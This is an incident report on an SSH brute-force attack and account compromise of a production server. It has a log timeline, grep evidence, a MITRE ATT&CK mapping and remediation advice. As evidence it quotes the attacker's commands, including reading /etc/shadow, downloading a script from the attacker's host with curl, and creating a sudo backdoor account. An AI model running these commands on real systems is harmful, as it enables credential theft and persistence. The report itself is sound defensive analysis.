# INC-0002: SSH brute force and account compromise on web-srv-01

## 1. Summary

On Nov 16 at 02:41:11, IP 203.0.113.50 started an SSH brute-force attack. After 118 failed attempts, it logged in to the `deploy` account at 02:44:56.

In that session, the attacker checked the user's privileges, read the file `/etc/shadow`, downloaded a script from its own server (02:47:11) and made it executable (02:47:23). Root's crontab was modified. A new account, `svc_backup`, was created (probably by the attacker). It was used to log in about 2 hours 25 minutes later, from a new IP (185.220.101.4).

It is unknown whether data was exfiltrated, whether the server contacted the attacker's server, or whether the script was executed.

## 2. Severity

- **Level:** Critical
- **Reason:** The attacker had root access on a production server and probably established persistence (a new sudo account and a modified root crontab). The password hashes in `/etc/shadow` were read and may be cracked offline.

## 3. Timeline

| Time (Nov 16) | Event | Source (log line) |
|---|---|---|
| 02:41:11 | First login attempt | `Nov 16 02:41:11 web-srv-01 sshd[14797]: Failed password for root from 203.0.113.50 port 35159 ssh2` |
| 02:44:52 | Last failed attempt | `Nov 16 02:44:52 web-srv-01 sshd[6283]: Failed password for deploy from 203.0.113.50 port 45220 ssh2` |
| 02:44:56 | Login accepted for `deploy` | `Nov 16 02:44:56 web-srv-01 sshd[5521]: Accepted password for deploy from 203.0.113.50 port 44871 ssh2` |
| 02:44:57 | Session opened for `deploy` | `Nov 16 02:44:57 web-srv-01 sshd[5521]: pam_unix(sshd:session): session opened for user deploy(uid=1002) by (uid=0)` |
| 02:45:36 | `id` run with sudo | `Nov 16 02:45:36 web-srv-01 sudo[21859]: deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/id` |
| 02:46:01 | `/etc/shadow` read with sudo | `Nov 16 02:46:01 web-srv-01 sudo[10115]: deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/cat /etc/shadow` |
| 02:47:11 | Script downloaded to `/tmp/.x` | `Nov 16 02:47:11 web-srv-01 sudo[23271]: deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/curl -o /tmp/.x http://203.0.113.50:8080/x.sh` |
| 02:47:23 | `/tmp/.x` made executable (`chmod +x`) | `Nov 16 02:47:23 web-srv-01 sudo[11742]: deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/bin/chmod +x /tmp/.x` |
| 02:47:53 | User `svc_backup` created (the log does not name who ran it) | `Nov 16 02:47:53 web-srv-01 useradd[13348]: new user: name=svc_backup, UID=1005, GID=1005, home=/home/svc_backup, shell=/bin/bash` |
| 02:47:55 | `svc_backup` added to the `sudo` group | `Nov 16 02:47:55 web-srv-01 usermod[6529]: add 'svc_backup' to group 'sudo'` |
| 02:49:23 | `crontab -e` run with sudo (root's crontab edited) | `Nov 16 02:49:23 web-srv-01 sudo[26956]: deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/crontab -e` |
| 02:49:28 | Root's crontab saved (replacement confirmed) | `Nov 16 02:49:28 web-srv-01 CRON[26718]: (root) REPLACE (root)` |
| 02:53:23 | Session closed for `deploy` | `Nov 16 02:53:23 web-srv-01 sshd[5521]: pam_unix(sshd:session): session closed for user deploy` |
| 05:12:44 | Public-key login accepted for `svc_backup` from 185.220.101.4 | `Nov 16 05:12:44 web-srv-01 sshd[9661]: Accepted publickey for svc_backup from 185.220.101.4 port 38112 ssh2` |

## 4. Evidence

All commands were run on `auth.log` (733 lines, Nov 16 00:00:34 to Nov 17 01:04:26).

| Command | What it proved |
|---|---|
| `wc -l auth.log` | The log has 733 lines. |
| `grep "Failed password " auth.log \| grep -oP 'from \K[0-9.]+' \| sort \| uniq -c \| sort -nr` | 118 failed attempts from 203.0.113.50, 3 from 45.155.205.9, 1 from 198.51.100.23. |
| `grep "203.0.113.50" auth.log \| grep -oP 'Failed password for (?:invalid user )?\K[^ ]+' \| sort \| uniq -c \| sort -nr` | The attacker tried 7 usernames (root 40, admin 25, ubuntu 15, test 10, postgres 10, oracle 10, deploy 8). |
| `grep "Failed password" auth.log \| grep "203.0.113.50" \| tail -n1` | Last failed attempt at 02:44:52 (3 min 41 s after the first, about 32 attempts per minute). |
| `grep "Failed password for deploy" auth.log \| grep -c 203.0.113.50` | 8 failed attempts on `deploy` before the login. |
| `grep "Accepted" auth.log \| grep 203.0.113.50` | Login accepted for `deploy` at 02:44:56. |
| `grep "deploy" auth.log` | Commands run with sudo in the `deploy` session (`id`, `cat /etc/shadow`, `curl`, `chmod`, `crontab -e`). |
| `grep "usermod" auth.log`, `grep "CRON" auth.log` | `svc_backup` added to the `sudo` group (02:47:55) and root's crontab replaced (02:49:28). These lines do not contain the word `deploy`. |
| `grep "svc_backup" auth.log` | The account was created at 02:47:53 and used at 05:12:44. |
| `grep "185.220.101.4" auth.log` | The new IP appears only once: the `svc_backup` login at 05:12:44. |
| `grep -c "198.51.100.23" auth.log` and `grep "198.51.100.23" auth.log` | 53 log lines, a normal user pattern (maria). |
| `grep "45.155.205.9" auth.log` | 6 log lines, all for the non-existent user `test`. |

## 5. MITRE ATT&CK

| Time | Tactic | Technique | Evidence |
|---|---|---|---|
| 02:41:11-02:44:52 | Credential Access (TA0006) | T1110.001 Password Guessing (probable) | 118 failed SSH logins, ~32 per minute, 7 usernames |
| 02:44:56 | Initial Access (TA0001) | T1078.003 Valid Accounts: Local Accounts | `Accepted password for deploy` |
| 02:45:36 | Discovery (TA0007) | T1033 System Owner/User Discovery | `sudo ... id` |
| 02:45:36+ | Privilege Escalation (TA0004) | T1548.003 Sudo and Sudo Caching (probable) | `sudo` as root by `deploy` |
| 02:46:01 | Credential Access (TA0006) | T1003.008 /etc/passwd and /etc/shadow | `sudo cat /etc/shadow` |
| 02:47:11 | Command and Control (TA0011) | T1105 Ingress Tool Transfer | `curl -o /tmp/.x http://203.0.113.50:8080/x.sh` |
| 02:47:53 | Persistence (TA0003) | T1136.001 Create Account: Local Account | `useradd svc_backup` |
| 02:47:55 | Privilege Escalation (TA0004) / Persistence (TA0003) | T1098.007 Account Manipulation: Additional Local or Domain Groups | `usermod ... 'svc_backup' to group 'sudo'` |
| 02:49:23-02:49:28 | Persistence (TA0003) | T1053.003 Scheduled Task/Job: Cron (probable) | `sudo crontab -e`, `CRON ... REPLACE` |
| 05:12:44 | Persistence (TA0003) | T1078.003 Valid Accounts: Local Accounts | `Accepted publickey for svc_backup` from 185.220.101.4 |

## 6. Impact

- **Affected:** `deploy` account (compromised), `svc_backup` account (created), root's crontab (modified), root access, password hashes in `/etc/shadow` (read).
- **Unknown:** whether `/tmp/.x` was executed, outbound connections from the server, what `svc_backup` did after the 05:12:44 login.

## 7. Actions

Recommended actions (not yet executed by the L1 analyst):

1. Preserve the evidence by saving `auth.log`. Do not delete accounts or files.
2. Terminate the active sessions and isolate `web-srv-01` from the network.
3. Disable the affected accounts (`deploy`, `svc_backup`) to cut the attacker's access.
4. Rotate the credentials of all local accounts.
5. Block 203.0.113.50 and 185.220.101.4 on the firewall.
6. Escalate to SOC L2 / Incident Response and the server owner.

## 8. Out of scope

- **45.155.205.9:** Not related. It made 3 failed attempts for the non-existent user `test`, 20 seconds apart, about 11 hours after the incident. It appears in only 6 log lines and has no relation to the malicious activity. Probably an internet scanner.
- **198.51.100.23:** Not related (legitimate user). It has 51 public-key logins and 1 password login for the user `maria`, plus 1 failed attempt followed by a successful login 9 seconds later (probably a typing error). It has no activity during the incident (02:41-02:53) and appears throughout the day.

## 9. Recommendations

1. Enable MFA for SSH.
2. Limit failed login attempts (for example, with fail2ban).
3. Enforce a strong password policy.
4. Disable password authentication on SSH (keys only). The compromise started with a password login.
5. Restrict SSH access to known IP ranges.
6. Restrict `sudo` and apply the principle of least privilege.
7. Create alerts for new user creation and crontab changes.
